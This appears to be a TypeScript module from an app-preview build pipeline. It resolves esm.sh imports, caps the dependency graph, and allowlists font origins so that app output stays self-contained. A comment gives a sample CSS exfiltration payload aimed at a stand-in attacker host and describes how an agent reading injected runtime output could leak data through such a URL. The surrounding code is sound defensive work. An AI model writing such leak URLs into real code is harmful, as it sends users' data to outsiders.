
import { defineSourceText } from "@/lib/i18n";
const ENTRY_CANDIDATES = [
  "src/main.tsx",
  "main.tsx",
  "src/index.tsx",
  "index.tsx",
  "src/main.jsx",
  "main.jsx",
] as const;
const EXACT_SEMVER_PATTERN =
  /^(0|[1-9]\d*)\.(0|[1-9]\d*)\.(0|[1-9]\d*)(?:-(?:(?:0|[1-9]\d*)|(?:\d*[A-Za-z-][0-9A-Za-z-]*))(?:\.(?:(?:0|[1-9]\d*)|(?:\d*[A-Za-z-][0-9A-Za-z-]*)))*)?(?:\+[0-9A-Za-z-]+(?:\.[0-9A-Za-z-]+)*)?$/;

export function normalizeSourcePath(path: string): string {
  const normalized = path.replaceAll("\\", "/").replace(/^\.\//, "");
  const parts: string[] = [];
  for (const part of normalized.split("/")) {
    if (!part || part === ".") continue;
    if (part === "..") {
      parts.pop();
      continue;
    }
    parts.push(part);
  }
  return parts.join("/");
}

export function resolveEntryPoint(files: Record<string, string>): string {
  const normalized = new Set(Object.keys(files).map(normalizeSourcePath));
  for (const candidate of ENTRY_CANDIDATES) {
    if (normalized.has(candidate)) return candidate;
  }
  const fallback = [...normalized]
    .sort()
    .find((path) => /\.[jt]sx$/.test(path));
  if (!fallback) {
    throw new Error(
      defineSourceText("The app needs a TSX or JSX entry file such as src/main.tsx."),
    );
  }
  return fallback;
}

export function resolveRelativeSource(
  importer: string,
  requested: string,
  files: Record<string, string>,
): string | null {
  const base = importer.includes("/")
    ? importer.slice(0, importer.lastIndexOf("/") + 1)
    : "";
  const unresolved = normalizeSourcePath(`${base}${requested}`);
  const candidates = [
    unresolved,
    `${unresolved}.tsx`,
    `${unresolved}.ts`,
    `${unresolved}.jsx`,
    `${unresolved}.js`,
    `${unresolved}.css`,
    `${unresolved}.json`,
    `${unresolved}/index.tsx`,
    `${unresolved}/index.ts`,
    `${unresolved}/index.jsx`,
    `${unresolved}/index.js`,
  ];
  const paths = new Set(Object.keys(files).map(normalizeSourcePath));
  return candidates.find((candidate) => paths.has(candidate)) ?? null;
}

function splitPackageSpecifier(specifier: string): {
  packageName: string;
  subpath: string;
} {
  const parts = specifier.split("/");
  const packageLength = specifier.startsWith("@") ? 2 : 1;
  return {
    packageName: parts.slice(0, packageLength).join("/"),
    subpath: parts.slice(packageLength).join("/"),
  };
}

export function esmShUrl(
  specifier: string,
  dependencies: Record<string, string>,
): string {
  if (!/^(@[a-zA-Z0-9._-]+\/)?[a-zA-Z0-9._-]+(?:\/[a-zA-Z0-9._/-]+)?$/.test(specifier)) {
    throw new Error(defineSourceText("Unsupported package specifier: {value0}", { value0: specifier }));
  }
  const { packageName, subpath } = splitPackageSpecifier(specifier);
  if (
    subpath &&
    subpath.split("/").some((segment) => !segment || segment === "." || segment === "..")
  ) {
    throw new Error(defineSourceText("Unsafe package subpath: {value0}", { value0: specifier }));
  }
  const version = dependencies[packageName]?.trim();
  if (!version) {
    throw new Error(
      defineSourceText("Dependency {value0} is not declared. Add it with an exact version before running the app.", { value0: packageName }),
    );
  }
  if (!EXACT_SEMVER_PATTERN.test(version)) {
    throw new Error(
      defineSourceText("Dependency {value0} must use an exact semantic version; received {value1}.", { value0: packageName, value1: version }),
    );
  }
  const versioned = `${packageName}@${version}`;
  const url = new URL(
    `https://esm.sh/${versioned}${subpath ? `/${subpath}` : ""}`,
  );
  const packagePrefix = `/${versioned}`;
  if (
    url.pathname !== packagePrefix &&
    !url.pathname.startsWith(`${packagePrefix}/`)
  ) {
    throw new Error(defineSourceText("Unsafe package subpath: {value0}", { value0: specifier }));
  }
  // esm.sh otherwise rewrites a package's own imports of its peers to
  // absolute URLs of versions it picks (recharts imports
  // "/react@^16.8.0 || ... ^19.0.0"), so the bundle carries a second React and
  // every hook in that package reads a null dispatcher. Marked external, those
  // imports stay bare and resolve, like the app's own, to its declared versions.
  const shared = Object.keys(dependencies)
    .filter((name) => name !== packageName)
    .sort();
  if (shared.length > 0) url.searchParams.set("external", shared.join(","));
  return url.toString();
}

export function sourceLoader(path: string): "tsx" | "ts" | "jsx" | "js" | "css" | "json" {
  if (path.endsWith(".tsx")) return "tsx";
  if (path.endsWith(".ts")) return "ts";
  if (path.endsWith(".jsx")) return "jsx";
  if (path.endsWith(".css")) return "css";
  if (path.endsWith(".json")) return "json";
  return "js";
}

export class RemoteModuleBudget {
  private readonly visited = new Set<string>();
  private modules = 0;
  private bytes = 0;
  private readonly maxModules: number;
  private readonly maxBytes: number;

  constructor(maxModules: number, maxBytes: number) {
    this.maxModules = maxModules;
    this.maxBytes = maxBytes;
  }

  add(url: string, bytes: number): void {
    if (this.visited.has(url)) return;
    this.visited.add(url);
    this.addBytes(bytes);
  }

  addChunk(url: string, bytes: number): void {
    if (!this.visited.has(url)) {
      this.visited.add(url);
      this.modules += 1;
      if (this.modules > this.maxModules) {
        throw new Error(defineSourceText("Dependency graph exceeds {value0} modules.", { value0: this.maxModules }));
      }
    }
    this.addBytes(bytes, false);
  }

  private addBytes(bytes: number, countModule = true): void {
    if (countModule) {
      this.modules += 1;
    }
    this.bytes += bytes;
    if (this.modules > this.maxModules) {
      throw new Error(defineSourceText("Dependency graph exceeds {value0} modules.", { value0: this.maxModules }));
    }
    if (this.bytes > this.maxBytes) {
      throw new Error(defineSourceText("Dependency graph exceeds {value0} downloaded bytes.", { value0: this.maxBytes }));
    }
  }
}

export function assertEsmShUrl(value: string, base?: string): string {
  const url = new URL(value, base);
  if (url.origin !== "https://esm.sh" || url.username || url.password) {
    throw new Error(defineSourceText("Remote import is not allowed: {value0}", { value0: url.toString() }));
  }
  return url.toString();
}

// Origins a stylesheet may pull a subresource from. A webfont is fetched and
// rendered; it never becomes code in this bundle, so it carries only what its
// own URL can carry. That is a different risk class from a module, and it is
// why these are allowed where remote modules are not.
//
// Named origins rather than a blanket `https:` because the agent authors this
// CSS while also reading untrusted runtime output, and a URL is a channel: an
// injected `@font-face { src: url(https://attacker/?leak=...) }` would be a
// quiet way out. The default set covers the ordinary cases; anything an app
// needs to *talk to* belongs on the brokered fetch path, not here.
//
// Keyed by CSP directive so the preview host's policy and the compiler's
// allowlist cannot drift apart. appPreviewCsp.test.ts pins them together.
export const STATIC_ASSET_ORIGINS = {
  "style-src": ["https://fonts.googleapis.com"],
  "font-src": ["https://fonts.gstatic.com"],
} as const;

const ALLOWED_STATIC_ASSET_ORIGINS: ReadonlySet<string> = new Set(
  Object.values(STATIC_ASSET_ORIGINS).flat(),
);

// esbuild reports a CSS `@import` as `import-rule` and a `url()` as
// `url-token`. Every other kind reaches a JavaScript module graph.
const STATIC_SUBRESOURCE_KINDS: ReadonlySet<string> = new Set([
  "import-rule",
  "url-token",
]);

export function isStaticSubresourceKind(kind: string): boolean {
  return STATIC_SUBRESOURCE_KINDS.has(kind);
}

export function isAllowedStaticAssetUrl(value: string): boolean {
  let url: URL;
  try {
    url = new URL(value);
  } catch {
    return false;
  }
  if (url.username || url.password) return false;
  return ALLOWED_STATIC_ASSET_ORIGINS.has(url.origin);
}

export function describeAllowedStaticAssetOrigins(): string {
  return [...ALLOWED_STATIC_ASSET_ORIGINS].join(", ");
}

export function assertSelfContainedOutput(
  javascript: string,
  externalImports: ReadonlyArray<{ output: string; path: string }>,
): void {
  // An external is tolerable only in the stylesheet, and only for an
  // allowlisted origin. Checking the output file it landed in -- rather than
  // trusting the resolver that let it through -- keeps this an independent
  // layer: a bug that marked a JS module external would still be caught here.
  const disallowed = externalImports.filter(
    ({ output, path }) =>
      !(output.endsWith(".css") && isAllowedStaticAssetUrl(path)),
  );
  if (disallowed.length > 0) {
    throw new Error(
      defineSourceText("The app build contains external imports: {value0}", { value0: disallowed
        .map((item) => item.path)
        .join(", ") }),
    );
  }
  if (/\bimport\s*\(/.test(javascript)) {
    throw new Error(defineSourceText("Runtime dynamic imports are not allowed in app previews."));
  }
}
